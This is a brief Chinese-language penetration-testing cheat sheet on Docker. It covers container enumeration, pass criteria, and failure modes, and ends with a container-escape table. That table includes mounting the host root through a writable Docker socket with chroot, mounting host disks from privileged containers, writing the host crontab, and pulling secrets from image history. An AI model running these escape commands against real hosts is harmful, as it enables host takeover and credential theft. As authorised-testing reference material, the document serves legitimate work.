# Docker 渗透

## 入口

先看 socket 与配置，再找逃逸。

```bash
docker ps
docker inspect CONTAINER
```

## 命令

| 目标 | 命令 |
|---|---|
| 列容器 | `docker ps -a` |
| 看挂载 | `docker inspect CONTAINER \| grep -A5 Mounts` |
| 进容器 | `docker exec -it CONTAINER sh` |
| 看镜像 | `docker images` |
| 拉镜像 | `docker pull IMAGE` |
| 导出镜像 | `docker save IMAGE -o img.tar` |

## 判据

| 判据 | 通过标准 |
|---|---|
| socket 可用 | `docker ps` 有输出 |
| 逃逸成功 | 宿主文件可读 |
| 镜像带密钥 | `history` 含 `ENV` 明文 |

## 产出

一句结论 + 逃逸路径 + 宿主可达资源 + 复现命令。

## 失败模式

| 现象 | 原因 | 处理 |
|---|---|---|
| `permission denied` | socket 权限 | 看 `ls -l /var/run/docker.sock` |
| 无容器 | 只装了 client | 找远端 daemon |

## 边界

只在授权主机与容器内操作。
## 逃逸路径

| 条件 | 方法 |
|---|---|
| socket 可写 | `docker run -v /:/host -it alpine chroot /host` |
| privileged | `mount /dev/sda1 /mnt` |
| hostPath | 写宿主 crontab |
| 镜像里有密钥 | `docker history --no-trunc IMAGE` |

